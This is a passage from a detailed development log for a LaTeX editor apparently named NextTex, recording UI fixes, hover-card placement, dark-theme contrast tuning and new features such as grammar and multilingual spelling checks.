remembers across a reload is read back through `BAR_ITEMS`, so the
three new ids are accepted the day they are listed; `sections.spec.ts`'s
remembered-drawer case walks People across a reload as it walks
Sections, `a11y.spec.ts` sweeps People (private and shared) and Build
(with nothing to fix) as it sweeps Download, and `layout.spec.ts` reads
the bar at 1000 by 800 with all eleven buttons and Settings inside the
window, Settings below Deleted.

## 58. The fit: the name row, the feet, the tab's ring, and References

The run after the frame, planned on 21 September 2026 against version 47
of the direction page and shipped as 3.3.0. The writer opened 3.2.0,
dragged the Files drawer narrower and found five things, each in its own
paragraph below, and each settled the same day.

**The name row is bound to the drawer (item 1.1).** "The project title
tab is not coupled to the launcher drawer width", and of the name running
on past the drawer into the editor, "ew". The page drew the left column
at a fixed width with the name cut inside it; the build gave the column
no width of its own, so it grew to the name, and a drawer narrower than
the name left the name hanging over the source pane with the tabs pushed
along after it. The fidelity render had only ever shown the drawer at its
remembered width, where the name fit, never at the 180 px it can be
dragged down to. Now `nx-left` states its width, the bar, the drawer and
the 1 px handle, and the name sits in a well (`NameWell` in
`chrome.tsx`) that measures itself on mount, on a new name and on every
change of width. Three ways of ending a name that does not fit were
drawn and the writer chose the fade, adding a glide: the name fades out
over the well's last 32 px with the chevron at the row's end, and resting
the pointer on it for a quarter of a second sets it gliding left at 40 px
a second until its end is in view, the fade travelling to the left edge
as the start leaves (one mask 32 px wider than the well, slid by that
32 px), and back quickly when the pointer goes. A name that fits carries
nothing of this and looks as it did; under `prefers-reduced-motion`
nothing moves and the tooltip, which has the whole name either way, is
the way to read it. The Files heading gives up its count before its word:
below 200 px of drawer the count is hidden, since at 180 the row had room
for "F…41" and four icons and not for the word. `layout.spec.ts` drags
the drawer to its narrowest in a project with a long name and reads the
column's width as the bar, the drawer and the handle, the source strip
starting where the column ends, the chevron inside the row, the count
hidden, the name's transform going negative under the pointer and back to
zero when it leaves, and none of it at 400 px; the fidelity harness
renders `frame-min` and `frame-min-hover` beside the page's two drawings.

**The feet are centred, and a class means one thing (item 1.2).** "The
buttons on the footer do not seems to be properly centered either. fix
those too." Measured in the running app, every control in all four feet
sat 2 px above its strip's centre line. The cause was one class with two
meanings: `.nx-foot` was the drawers' own foot rule, `padding: 6px 8px
10px; gap: 6px; margin-top: auto`, used by Deleted and by the
bibliography drawer, and the frame run put the same class on the four
28 px strips for their surround colour. An unlayered component rule beats
Tailwind's layered utilities, so the strips' 12 px sides and 16 px gaps
lost to 8 and 6 as well, and the lopsided padding put every control 2 px
high; and the two drawer feet, for their part, had taken the surround
colour they were never drawn on. The drawers' rule is `.nx-panel-foot`
now and `.nx-foot` is the strips' colour and nothing else, so the strips
have the air their markup states and their controls sit on the centre
line, and Empty the trash sits on the drawer's own plane again.
`feet.spec.ts` reads every visible control in each of the four feet
against the strip's middle, within half a pixel, and the strip's padding
as 0 over 12; the fidelity harness's `frame` shows the feet beside the
page's strips. The style guide's kit section now carries the rule.

**The tab's focus ring is the guide's (item 1.3).** The writer's picture
of the open tab had a purple rectangle around it. It was the page-wide
keyboard ring, `:focus-visible { outline: 2px solid var(--pen);
outline-offset: 1px }`, landing on the tab's inner button: square where
the block is rounded, outside the block, and in the pen colour that
means "Claude is editing this", where the style guide gives every
control's ring the hint colour. The tab's name button paints no ring
now, and the tab's block paints the guide's, 2 px in the hint colour at
an offset of minus 2, inside itself and following its top corners
(`.nx-tab:has(> button:first-child:focus-visible)`); the close button,
the tab's second button, keeps its own. On the open tab the ring closes
the block's bottom edge for as long as the keyboard is on it, which is
right: the ring says where the keyboard is and goes when it moves.
`tab-strips.spec.ts` reaches the tab with Tab from the drawer's foot and
reads the block's outline as solid, 2 px, the hint token, minus 2 px,
and the button's as none, in both themes; the fidelity harness renders
`tab-focus`. The guide's behaviour list carries the rule.

**A drawer draws no state before it knows one (item 1.4).** Raised by
the writer mid-plan: "The 'Read a folder of PDFs' button in the Papers
drawer kind appears for a fraction of a second and flashes out. why?"
The drawer's counts started at zero, and zero drew "Nothing in the
bibliography yet" with its button the moment the drawer opened; when the
server's answer landed and the bibliography had entries, "references.bib
holds N entries" replaced it. The card was on screen for the round trip.
A sweep of the other drawers found the same shape in two: Deleted drew
"Nothing deleted" and History drew "Nothing yet for main.tex" for their
round trips, each from a list that starts empty and is filled by its
first answer. Each of the three now holds a `known` flag, false until
the first answer or its failure, and draws its empty state only when it
is true; the field, the heading and a list with rows in it render
regardless, and History's flag is per scope and resets when the file
changes, not when a build re-reads the same file. `papers.spec.ts` and
`history-trash.spec.ts` hold the routes back by 700 ms, open each drawer
and assert that no empty sentence shows during the delay and the right
one shows after it. The rule for a drawer: an empty list before its
first answer means nothing is known, not that nothing is there.

**The Papers drawer is called References (item 1.5).** At the writer's
word, mid-plan: "Instead of 'Papers' call the drawer 'References'". The
drawer is the bibliography's front door and its foot checks the entries,
so it is named for what it manages, and the bar's fourth button, the
drawer's heading and the button's accessible name say References; the
tutorial, the README and the direction page follow. The code keeps its
older names, the id `papers`, the testid `bar-papers`, the remembered
drawer key, `PapersPanel.tsx` and `PapersIcon`, since a rename there is
churn a writer never sees; the sections above that say "Papers" name the
drawer as it was called when they were written. `toolbar.spec.ts` reads
the button's name and the drawer's heading as References.

## 59. The hover cards are a choice, by kind

An editor wheel gesture closes the current card. After 250 ms at rest,
the enabled card for the text now under the pointer can appear without
another mouse movement. Scrolling to restore a reading position does
not start a hover. A key press, leaving the editor or losing window
focus cancels a pending card.

Raised by the writer after 3.3.0, on 21 September 2026: "i want a toggle
for the in editor hover previews. make it so that the user can control
which ones get a hover preview. Equations, tables, figures and
references etc." The editor drew six kinds of card when the pointer
rested on something in the source, an equation typeset, a table drawn,
a figure's picture, what a reference points at, a citation's record, an
input's file, and there was no way to turn any of them off. The visuals
were left to me and drawn on the direction page's settings section
before any code, in both themes, with the switch on and off; the writer
approved them the same day.

**Two rows on While you write.** After the spelling rows and before
Keymap, since they are about what the editor shows while writing.
*Hover cards* is the kit's `Switch`, on by default, and while it is off
its subtitle says what still happens in the pattern the project's
switches use: "Ctrl-click still follows a reference or a file", in the
platform's both forms as the compile sentence is. *Show for* is present
only while the switch is on. Its title sits on its own line and its
control, six toggle chips in one line under it, wraps only when the
sheet is narrow: Equations, Tables, Figures, Cross-references,
Citations, Files. Chips rather than six switch rows because six rows
would take the group from four to ten, and the cognitive-load principle
spends its boldness against exactly that. The switch is kept beside
them because "not now" is one gesture and the kinds come back as they
were. "Cross-references" and "Citations" rather than "References", which
is the bibliography drawer's name since 3.3.0 and would read as `\cite`.

**The toggle chip joins the kit.** `ChipToggle` in `controls.tsx`: a
button with `aria-pressed`, the chip's own shape on the second surface
in the ink at weight 500 when on, hollow and outlined in the line colour
in the third ink when off, the shape `ChipButton` already takes for a
format that is not there yet. No check glyph: fill against outline is a
shape difference, six glyphs would be noise, and the attribute carries
the state for a screen reader. The pointer's wash sits on either. A
settings row whose control is a run of chips takes `data-stack` and
puts the control under the title.

**Two rules.** The thing a `\ref` card draws under its line follows that
thing's own chip, so Figures off means a reference to a figure keeps its
number and its place but not the picture: a writer who turned the
picture card off did so to stop seeing it, and it should not come back
under a reference. And with Equations off the hover's cascade goes on to
the table and the links rather than stopping, so a `\label` inside an
equation still brings its cross-reference card. The choice is per
browser like the rest of the group, takes effect on the next hover with
no reload, and Reset this computer's choices restores every chip.
Ctrl-click, completions and F2 are untouched; the Files drawer's card
beside an image's row is a drawer hover, not an editor one, and is not
governed here. `hover-cards.spec.ts` turns the switch off and asserts no
card of any kind and the Ctrl-click still following, turns one kind off
and asserts the others still draw and the reference's card comes
without its equation, reloads for the memory, and resets.

## 60. The preview settles on its own

Raised by the writer on 21 September 2026, after 3.4.0: "some figures
were out of place. when I commented them out, built the doc without
them, then uncommented and rebuild everything was fine." Asked which
they saw, they chose figures on the wrong page rather than a picture
drawn in the wrong spot.

**The reading.** Their project has no `\include`, so no partial build
ever ran there, and the preview's page cache is stamped on every build,
so it was not a stale tile. Compile as you type is one engine pass, and
a single pass typesets against the last pass's aux files: wherever an
edit changed what a reference, a citation or a page number says, the
page flow of that pass, and with it where a `[h]` figure lands, is one
pass behind (their last log has six "`h' float specifier changed to
`ht'" lines). The engine says so in its log and nothing read it; the
full pass the scheduler knew it needed waited for a build nobody
triggered. Their cycle worked because it ended in Rebuild everything, a
latexmk run that reruns the engine until the layout is stable.

**The change.** Nothing new to see and nothing to press: a fast pass
that leaves the document unconverged is followed by one settling build,
a full pass, after its own result has gone out, so the preview shows
the fast pass at once and the settled layout a moment later, with the
strip's dot breathing for the second build as it does for any. A
keystroke supersedes it; it never spawns another. The strip keeps its
words. `settling.spec.ts` types `\newpage` into an input file whose
text names the page a later section is on and reads the number back
out of the PDF: without the change it says "1 of 3" for ever.


## 61. Clear of the text: the hover card and the verb row

Raised by the writer on 22 September 2026, after 3.4.2, as "a serious
tune up of the hover previews and the action menu that comes up upon
text selection". The hover cards "often block the thing being hovered
on and disappear when I try to click any buttons on it"; the only way to
reach *Find references* was a card that had popped up under the pointer,
where it hid the reference or the equation, table or figure code, or a
scroll that brought the pointer onto a card above. The selection menu
had "no order to where it appears", sometimes over the selected text,
sometimes off the editor's frame, sometimes half under the preview pane.
They asked for the placements to be verified visually and refined
iteratively, without a mock-up round; the direction page carries the
result as the record of what was built.

**What the renders showed.** A probe drove both surfaces at 100 % and
125 % interface size. Both complaints had one cause: the shell is scaled
with `zoom` for the interface size, so a measurement from the browser
comes back in viewport pixels while the thing is drawn in shell pixels,
and anything that wrote the one as the other landed off by the factor.
The verb row's `placeRow` mixed the two, and at 125 % the row for a
paragraph at the foot of the view landed below it and off the pane. The
hover cards were CodeMirror's `hoverTooltip`, whose tooltip layer did
the same: at 125 % an `\eqref` card for a line at y 884 was drawn at
y 811 to 1048 and x 683 to 1058, on the hovered line, into the preview
pane, its buttons below the window, and a 20 px travel toward them lost
it at the second step, since the layer closed the card the moment the
pointer was neither over the range nor inside the card. At 100 % a
five-line equation near the top of the view had its card pinned to the
top over its own lines, because the layer anchors on the range's first
line and clamps. And a click on *Find references* opened the drawer and
left the card open, since the button ate the mousedown that would have
closed it.

**One rule for both, `placeClear`.** Anything that floats over the
editor about a piece of its text is placed by one function, the verb
row's ladder generalised: above the block's first line when there is
room, below its last line when there is not, else at the pane edge
nearest the pointer, a rung the row lacked (it took the foot whatever
the pointer was near); the left edge at the text, clamped inside the
pane; a 4 px gap; every input in shell pixels. The block is the whole
hovered range, so an equation's card sits above `\begin` or below
`\end`, never between them. The function says which side it chose.

**The card owns the pointer.** `hover-card.ts` replaces the tooltip
layer with a `ViewPlugin`: the card appears once the pointer has rested
250 ms, is appended to `.cm-editor` so it is clipped by its own pane and
never by a neighbour, is placed by `placeClear` from the range's line
blocks and placed again when it grows (the maths when KaTeX lands, a
figure when its thumbnail does), and stays while the pointer is over the
range or the card, going 300 ms after it has left both, at once on a key
press, a scroll, a mousedown outside it, a change to the thing itself or
the window losing focus. Until 8 October 2026 any change to the document
closed it, so a co-author typing three paragraphs away took the card from
under a resting pointer, which drew nothing until it moved; a change
elsewhere now carries the card with its text
(`e2e/specs/latex-links.spec.ts`, "a reference's card stays while a
co-author types somewhere else"). A mousedown on the card is kept from the editor, so a
press on a button is an ordinary click that moves no selection, and the
card goes after the click, the drawer it opened being where the writer
looks next. A pointer that has left and comes back to the text gets a
fresh card, since a build may have landed the reference's number
meanwhile; one that comes back to the card keeps it. A card below the
text puts its button row on its top edge, nearest the text, so the
shortest path from the token reaches it first.

**What the renders show now.** At both sizes a reference low in the view
has its card above the line with a 4 px gap, inside the pane, and a 20 px
travel to *Find references* keeps the card at every step; the click opens
the search drawer and the card goes. The same reference at the top has
its card below, buttons uppermost. The equation hovered on its third line
has its card below `\end{equation}`, over none of its lines. A scroll puts
the card away. `hover-card-placement.spec.ts` drives those four cases at
100 % and 125 %; `verb-row-scale.spec.ts` the two selections;
`menus-contrast.spec.ts` lists the card among the surfaces it measures
and sweeps; `rename.spec.ts` presses the buttons with a click now.

## 62. The dark floor rises

Raised by the writer on 22 September, after the placement work: "the
dark theme's dark floor needs to be raised. do it the same way you are
adjusting the figure placements. iteratively test and find a sweet spot
most users will find pleasing. the goal is to have enough contrast so
everything is readable even in a lit environment while not being harsh
on the eyes. a user needs to be able to use the app for long stretches
of time comfortably whether it's editing the text or using the UI."

**What was wrong.** The four dark surfaces sat at L* 3, 7, 11 and 17:
`#0A0C0B`, `#121614`, `#1A1F1C`, `#262C28`. Near-black grounds under
near-white type put body text at 15:1 on the page, which is not
readable so much as glaring, with the halation that comes with it; in a
lit room the frame vanished into the monitor's bezel and the panes lost
their separation from it. Section 2 had chosen the near-black surround
on purpose, so that the page would read as the only lit object in the
room; it still does, at the new floor, because the surround is still the
darkest plane and the page shadow is unchanged.

**Three floors, rendered and measured.** The same green-biased grey was
lifted in oklab with its hue and chroma kept and the 4 L* steps between
the four surfaces kept, at three heights: `--surface` at L* 12, 16 and
19, the other three stepped with it, and the second and third inks
lifted with each so that `--ink-3` keeps 4.5:1 on `--surface-3` and on
the selected row's wash over `--surface-2`, the tightest pairs in either
theme (the a11y sweep measures the second, which the token tests do
not; at the first lift it came out at 4.45:1), and `--ink-2` keeps 8 L*
above it.
Each was injected over the running app in the dark theme and the
workspace and the projects screen rendered. The lowest was too modest
to answer the complaint; the highest went grey, and squeezed the ink
ladder to under 10 L* between `--ink` and `--ink-2`, so the three inks
stopped reading as three. The middle one is the floor now:

| Token | Was | Is | L* |
|---|---|---|---|
| `--surround` | `#0A0C0B` | `#1B1F1D` | 3 to 11 |
| `--surface` | `#121614` | `#232825` | 7 to 16 |
| `--surface-2` | `#1A1F1C` | `#2D322F` | 11 to 20 |
| `--surface-3` | `#262C28` | `#3A3E3C` | 17 to 26 |
| `--ink-2` | `#B0B5B0` | `#C3C8C3` | 74 to 80 |
| `--ink-3` | `#909892` | `#A9B2AB` | 62 to 72 |

Body ink on the page goes from 14.7:1 to 12.1:1, on `--surface-3` from
11.5:1 to 8.7:1; every accent stays above 4.65:1 on `--surface-2`; the
six syntax families stay above 7:1 on the page and keep their distance
from the prose. A softer body ink was tried alongside, `#DCE1DB`, and
took the blue syntax family under its 14 L* from the prose, so `--ink`
stays `#E3E8E2`: the floor is what took the glare off, not the ink.

**Everything that copies the palette moved with it.** The sign-in page's
hand-written copy in `server/main.py`, the `theme-color` and the inline
favicon in `frontend/index.html`, the icon script's ground and the icons
it draws, the five dark SVG illustrations and the logo under `docs/`,
the palette table in section 2, the direction page's dark tokens, and
the README's thirteen screenshots, regenerated. `contrast.test.ts`
measured every pair the stylesheet names before the change was kept.

## 63. Two Downloads that were still links

A sweep is only as good as the shape it forbids, and this one forbade a
road instead.

On 18 September at 03:44, `162a105` gave the image viewer its own
*Download*, written as an anchor with the `download` attribute on the
file route, because a figure could be saved only from the tree's row
menu, one pane away from where a person looking at the figure is
looking. At 16:07 the same day, `43e9c2c` found that from inside an open
project over the tailnet's HTTPS address Chrome cancelled such a
download before sending a byte, once the page had been open about ten
seconds, and moved every control onto `download` in
`frontend/src/chrome.tsx`, which fetches and saves the blob. Its own
body named the five broken controls the writer had, the figure viewer's
among them. Its diff touched `FileView.tsx` and converted the *other*
Download in that file, the card for a file nobody can draw, and left the
viewer's anchor where it was. The guard it installed was to delete
`startDownload` from `api.ts` so nothing could reach for the link again,
and that guard could not have caught this: the anchor had never called
`startDownload`. The preview strip's *Save this PDF as it stands*
survived for the same reason.

So both are buttons on the helper now, and the guard is the shape rather
than the road: `frontend/src/no-link-downloads.test.ts` reads every
`.tsx` under `frontend/src/` off disk and fails on any anchor carrying a
`download` attribute, naming the file and the line. It matches across
lines, because the viewer's anchor spanned seven of them and a
line-at-a-time search would have passed on the very defect that prompted
it, and it blanks comments first, because chrome.tsx's explanation of
this failure quotes the shape it forbids.

The preview strip's control had a second fault nobody had reported. It
pointed at `GET /api/projects/{id}/pdf`, which sends no
`Content-Disposition`, so a bare `download` attribute fell back to the
URL's last path segment and the page was saved as `pdf.pdf`, the browser
having supplied the extension itself. The name is made in the page now,
from the document's stem, and `e2e/specs/pdf-zoom.spec.ts` asserts the
saved name, the leading `%PDF`, and that no build started while the file
was saved, which is that control's whole promise. It had asserted the
anchor's `href` and its `download` attribute, both of which stayed true
for as long as the file came down under the wrong name.

Neither of these is the writer's own report. That one names the tree's
row menu, which has been on the fetch helper since the sweep. It was
never reproduced here, and on 23 September the writer said it works now,
so it left the backlog.


## 64. Left alone on purpose, and why

The backlog carried a section of things deliberately not done, each with
its reason, to be revisited only if something changed. On 24 September
2026 the writer asked for every one to be judged again. One was built,
the unnumbered heading in section 36's inverse search, and the rest are
recorded here as decisions, so the reason outlives the backlog line.

**The project tree is walked twice per open.** `Project.tree` and
`DependencyGraph._source_files` each descend the project with the same
exclusions. On the bench's 2602-file thesis the walk is 4.6 ms of a
31 ms open, so the plumbing to hand one walk to the other costs more
than it saves. Revisit if the walk gets more expensive.

**The Sections panel has no selection verbs.** Selecting a section in the
editor already offers them, and a second entry point would put a hover
control on every row of a panel that can hold forty, for a shorter road
to something already reachable.

**Two documents whose stems match cannot both be on the strip.** The
jobname is the stem, so `variants/acme/resume.tex` beside `resume.tex`
would build to one `resume.pdf`; the session refuses the second with a
notice. A jobname made from the relative path would end it, and was not
chosen: the writer keeps names unique across their folders, and
`main.pdf` is what every Makefile pointed at a project expects.

**Another window's removal of a preview closes no tabs here.** The strip
is shared and the tabs are each window's own, so `previews_changed` from
elsewhere moves the strip and nothing else. Wiring it to the tabs would
also fire for this window's own removal.

**Escape within 100 ms of a keystroke closes the pending completion query
rather than the extra carets.** That is CodeMirror's own rule, met while
testing column selection. Nobody presses that fast; the test's wait says
why it is there.

**Building a session walks the project on the event loop.** About 17 ms
on the 2602-file thesis, once per cold open. Building the session in a
thread was tried and reverted, because pycrdt's documents belong to the
thread that built them; moving only the walk means threading a listing
through a function called from ninety-nine places. Not worth 17 ms once
per open.

**A settled edit records its version inside the flush.** A sha256 and a
zlib pass on the loop, about 1.5 ms on a 900-line chapter, once per pause
in typing. The ordered per-session queue that would move it off the loop
is more machinery than that. Worth doing if it crosses about 5 ms.

**A script never runs on its own.** Not on save and not after the agent
edits it. The agent's runs pass the permission fence with the script as
the card's text, and an automatic rerun of code the agent just wrote
would be the fence's one hole.

**Captured figures are PNG only.** `plt.show()` is kept at 150 dpi, and a
figure saved through the seeded helper is a PDF in `figures/`, so the
vector copy exists where it matters. Nobody has asked for the shown copy
in vector form.

**A file that appears outside NextTex begins its history as it arrived.**
Its earlier state was never anywhere NextTex could see, so there is
nothing to record; a file that already has a history keeps its earlier
states there.

**A document dropped by an outside move comes back as a followed one.**
Telling "asked for" from "followed" for a document the strip lost and
regained needs an origin the strip does not keep, and the only place it
could live is the `previews.json` format change section 34 declined.

**`PasswordNudge`'s dismissal cannot be undone from the nudge.** Argued in
that file's own header; the action is still behind the cog.

**The report form's "Where NextTex runs" is a text field, not a
dropdown.** The footer fills it with one line, platform, how NextTex is
started, Python and browser, which no single choice holds, and the form
is useful only because the footer prefills it from the URL. GitHub's
form schema says an `id` is what a URL prefills, and does not say that a
dropdown takes a prefilled value; that could not be confirmed from
here without a signed-in browser, and a dropdown that came up empty
would lose the one field the footer answers for the writer.

**The Emacs keymap is a vendored copy of `@replit/codemirror-emacs`
6.1.0,** under `frontend/src/vendor/`, because the package's ESM build
marks its own key registration as pure and a bundler drops it. Checked
against the registry again on 24 September 2026: 6.1.0 is still the
newest release. An upgrade means vendoring again by hand, and
`keymaps.spec.ts`'s `C-k` against the real build is what says the keys
arrived.


## 65. Two things the app knew and did not say

Both drawn on the direction page on 24 September 2026 under the fifth
run's delegation, and built as drawn except where this section says.

**A deletion the writer did not make says so.** Since 3.6.6 a trash entry
carries `source` and `why` when nobody here asked for it: a
collaborator's deletion followed onto this disk, or a file replaced
while rejoining a share. The Deleted drawer showed neither, so a figure a
collaborator deleted looked like the writer's own doing, in the one place
somebody looks when a file has gone. Those rows now carry a second line,
the entry's own sentence with a capital, "A collaborator deleted it" or
"Replaced when rejoining the share", through the kit's `Row` and its new
`note` slot; an ordinary row is unchanged. The drawing said "Deleted by
Mira". The sync that carries a peer's deletion is a flag on the
manifest's record and says nothing about who set it, so the name is not
known here, and the page was redrawn to the sentence that was built.

**A failed update check keeps its useful half.** git's reason sat on one
line beside Try again and was truncated, and on the Windows laptop at
125 percent the half that went was the useful one, "Could not resolve
host". It has two lines of its own now, under the headline, in the
source face since they are the machine's words, clamped with the whole
of it in the title, and Try again is under them with "This machine may
be offline." at the line's end. The app bar's control said "Check for
updates" after a failed check, as if there were nothing to report; it
says "Could not check for updates" now, and when the last check that
reached the repository had found an update waiting, it keeps saying "An
update is waiting", since a failed check is no news about that.
`update-state.test.ts` holds the three answers and `update.spec.ts` the
sheet and the label.


## 66. Comments

A selection, a highlight and its replies share an ID. Use Add comment
on the selection toolbar or Ctrl+Alt+M, or drag with the brush. A short
selection gets Add comment alone. The Agent verbs still wait for twelve
characters. The toolbar measures its size again as the drag grows, so its
full set of actions clears the selected paragraph even when labels wrap.
The gutter takes no room until the first annotation appears.

**The card.** The editor and both previews place the same card beside the
selection, using another side when needed. In source, the card clears all
visible fragments of the selection, including inline math. A line break
alone anchors the card at the start of the selection. A new mark takes
focus in the instruction. It saves automatically. Ctrl+Enter commits and
closes. Leaving an empty card keeps the mark. Hover exposes the same editor
without taking focus. A click on highlighted text or the gutter icon opens
the conversation.
The reply field sends only on request. Overlapping marks can be cycled
inside the card. The author can suggest a replacement for one exact source
selection. Accept checks the original words and records the change as an
ordinary edit.

**Purpose and status.** New LaTeX annotations enter the revision queue in
amber. Discussion only in More toggles a blue discussion, excluded from
revision. Other text files and imported legacy discussions stay available
for collaboration. A checked Agent change appears in green. Adding a
comment immediately starts another round. Acceptance archives the entire
conversation. Solo threads can be deleted immediately. A thread with other
writers' contributions requires confirmation by the author or a project owner.
Undo validates the revision before restoring state.

**The drawer.** All, Pending, Modified and Discussion filter active records
in file and line order. A click locates the source and current preview.
Missing text keeps its excerpt and a rebind action. Resolved folds away
the history and offers Reopen. The reply letter uses located, unresolved
discussions with text.

`e2e/specs/comments.spec.ts` checks collaboration and keyboard navigation.
`e2e/specs/annotations.spec.ts` follows the same ID through two rounds,
acceptance, undo and reopening. The API tests cover migration and conflicts.


## 67. Where a citation is missing

The roadmap's sixth item: an agent action that reads a section and names
the claims with nothing cited, using the literature search it already
has for the suggestions; it proposes, the writer adds. The selection
toolbar refuses a Cite verb because a citation is never composed for the
writer, and a verb there that seemed to produce one would be a promise
this app does not make, so this is a third built-in prompt beside the two
reviews, `/missing citations`, and not a verb. Its text asks for every
claim a reader would expect a source for, quoted; looks first in the
papers already collected with `search_library` and then in the
literature with `find_papers`; proposes at most three records a claim,
each with what in the paper supports it, and says plainly when nothing
does; and never writes a `\cite` key or an entry, since a record goes in
only through `add_reference`, from the publisher's record, when the
writer asks. It edits nothing. The prompt list draws it like the other
two, its first line as its hint; a first line longer than 140 characters
is cut at a word and ends with an ellipsis, where it had been cut
mid-word, which the fidelity render of this menu showed on the critical
review's hint. `tests/test_prompts.py` holds that it
ships and names the three tools and the two refusals.

## 68. What a venue's own system reads

The roadmap's last item: three more kinds in the submission check, each
something a venue's upload form or its accessibility pass reads and
none of which stops a build. The PDF's own title and author, which a
library, a search engine and a screen reader show for it, are read with
`pdfinfo`, the poppler tool the page count already used; an empty one is
a warning whose fix names hyperref's `pdfusetitle`. A blind submission
is expected to have no author there, so for one the empty field is
quiet and a filled one is a blind-review error, because `pdfusetitle`
copies `\author` into a place no reader of the page sees. A figure with
no alternative text is a warning at its `\includegraphics`, cleared by
graphicx's `alt=` key or, in an ACM paper, by a `\Description` before
the figure ends. PDF/A is asked of the project rather than guessed: a
third switch, *Wants PDF/A*, under *Blind review*, kept as `pdfa` in
`nexttex.toml` beside the other two venue facts so a co-author's check
agrees, and when it is on a preamble with neither `pdfx` nor a
`\DocumentMetadata` that names a PDF/A standard is one error. The check
does not validate the PDF against the standard; veraPDF is the tool for
that, and a Java runtime is too much to ask of a writer's machine for a
row whose whole job is to say what to load. Drawn on the direction page's
"Before you submit: metadata, alt text, PDF/A" section, redrawn after
the build with the switch and the rows as they came out.

## 69. An equation as an image

The roadmap's fifth item: an equation typeset on its own and handed back
as SVG or PNG, for a slide or a message. It lives on the formula card,
which already stays for the pointer and already carries buttons on its
neighbours, because the editor's right-click is the browser's, apart
from the spelling menu on a marked word, and taking more of it would take
the browser's copy and paste away. Two quiet
buttons, Copy as SVG and Save as PNG, and under them one line that says
what happened: copied, saved, or what TeX said when the equation did not
build. SVG goes on the clipboard because a slide editor and most message
boxes take pasted SVG text, and a PNG is saved because an image on the
clipboard is not something every browser lets a page write. Where the
clipboard is closed to the page, over plain HTTP away from localhost,
the SVG is saved instead and the line says so. The image is not the
card's KaTeX rendering: it is set by the project's own engine with the
document's own preamble, so a `\newcommand` and a font package hold,
which is the point of asking for it. Every other card closes after its
button is pressed, since the button opens something elsewhere; these
two leave the card open, because their answer is on it. Drawn on the
direction page's "An equation as an image" section, redrawn after the
build so the buttons stay above the line.

## 70. Reading git's history

The roadmap's fourth item, and the one that reverses part of "four git
buttons": the fifth button is still a terminal, but reading history is
not a command, since nothing it does can lose work. The Git drawer gains
two things under the changes. *History* lists the newest hundred
commits, subject over author, day and short hash, and a commit opens to
its patch in the drawer, drawn by the same `Patch` a changed file opens
to, so a writer reads one kind of patch in one place. *The line you are
on* follows the caret and says which commit last touched that line and
who made it. It is a block in the drawer and not a gutter, which would
be on all the time for something asked about rarely, and not a
right-click, which in the editor is the browser's. It asks git about the
editor's own text rather than the file on disk, so a line typed a moment
ago says "Not committed yet" instead of naming whatever commit held that
line number. An author is a plain name, "You" when the email is this
machine's git identity: a git author is not a collaborator the presence
colours know, so the drawing's coloured names were dropped when it was
built. Staging, branching and merging stay in the terminal.

## 71. Spelling in other languages

The roadmap's third item. A German, French, Spanish or Portuguese project
is checked in its own language, and the choice is the project's, on the
settings sheet's *This project* group, because every collaborator needs
the same answer. The row is the kit's segmented control of five names,
where the drawing had a dropdown, since the kit has no dropdown and five
short names fit. Until somebody chooses, the main document's `babel` or
`polyglossia` line decides and the row quotes it, "Suggested by
`\usepackage[ngerman]{babel}`"; choosing English over it writes
`language = "en"` so the line stops deciding, and choosing English with
nothing to overrule writes nothing.

The engine is Hunspell, compiled to WebAssembly, not a word list and not
an affix engine written in JavaScript. The spike measured all three: a
flat list cannot hold German's compounds; nspell, the JavaScript one,
rejected "Lösungsmittel" and took ten seconds and over three hundred
megabytes to load French; Hunspell loaded each language in 0.1 to 0.7
seconds, accepted the compounds, and is what LibreOffice and Firefox
check with. It is a 740 kB chunk that only a project in one of the four
languages ever fetches. The lists are Hunspell's own, from
`wooorm/dictionaries`; their licences, GPL for German and LGPL or MPL for
the rest, are fine to fetch and use and are not NextTex's MIT to
redistribute, so they are fetched on first use, once per machine, pinned
by version and hash, and the status strip says so once: "Fetching the
German word list, 1.1 MB, once". The fetch is the eighth thing in the
README's account of what leaves the machine.

Grammar stays English only, for R1 to say when it lands.

## 72. Outside edits, merged and named

Raised by the writer on 24 September, after asking how outside edits are
reconciled: "make sure the mechanisms are robust ... I want outside
edits to be reconciled and to show up on the history as outside edits
to file on disk." Reading the mechanism against that turned up two ways
it lost work and one way it misnamed it.

- **The fold is a merge.** An outside write was diffed against the
  document, so anything the document held that the file did not, typing
  inside the flush's debounce or a collaborator's edit not yet written
  out, read as deleted on disk and was deleted. The last text this
  install wrote is the ancestor of both, so the fold now merges: changes
  on either side that do not touch are both kept, and where both changed
  the same words the file wins, the rule the writer set for a file and a
  document that disagree, with the document's text kept as a version
  first. Section 88 replaced that rule: both versions are kept now.
- **An empty read waits.** An editor that truncates before writing can
  be read in between; a file read empty over a document that is not is
  read again 300 ms later, and folded empty only if it still is.
- **History says "On disk".** A version the watcher records, or the fold
  at open records for an edit made while NextTex was stopped, is the
  disk's: "On disk", or "On Mira's disk" for a collaborator's, in the
  second ink since nobody here typed it, with the reason line under it
  as before. Drawn on the direction page's "Outside edits in History"
  section and built as drawn.

Found on the way: typing in a Markdown note rebuilt the paper at every
pause, because a file no document reads was sent to every document; it
now goes to none, and the flaky History spec that counted builds around
a Markdown keystroke was that.

## 73. Reading the page: dark, two at a time, turned

The roadmap's second item, which two earlier runs left because pdf.js's
own page colours recolour the finished canvas, figures and all. The
answer was to find where the figures are: the page's operator list names
every image and every form XObject, which is what an `\includegraphics`
of a PDF becomes, under its transform, so the page is drawn dark and the
figures are painted back from the render as it was.

The three choices are one button, *View*, in the preview's foot with a
short menu: *Dark page* and *Two pages side by side* as checks, then
*Rotate a quarter turn* and *Back upright*. Three more controls would
crowd a strip that already drops some as the pane narrows. The drawing
called the button Page; the Scroll and Page pair beside it already says
Page, so it is View, recorded as a deviation on the direction page.

The dark page is the dark theme's surface and ink, never black and white
turned inside out, per the comfort floor; a light shell gets the same
dark page, since the reader asked for a dark page, not for the shell's
colours. Links keep their hue. A TikZ drawing set inline is part of the
page and darkens with it. Two pages open as a book does, one and two,
three and four. A turn is a quarter at a time and survives a reload, as
the other two do, per browser. SyncTeX works both ways in every mode.

## 74. Grammar, locally

The roadmap's first item and the last built. Harper checks grammar and
style in the browser, with no model and no network: its WebAssembly is
part of the install and is fetched from it the first time grammar is
switched on. A finding is drawn the way a misspelling is, in the same
ink, dashed where spelling is dotted, because one accent has one meaning
and the two should read as one family. The menu is the same menu: Harper's
sentence at its head, its replacements, then *Ignore for now* and *Ignore
in this project*. *Ignore for now* reached the spelling menu too, so the
two menus match.

The switch is under *While you write*, beside Spelling and per computer
like it, rather than on *This project* where the drawing had it: whether
to have a checker at all is the writer's own preference and not a thing
a co-author should be handed. Its note says the two things worth knowing
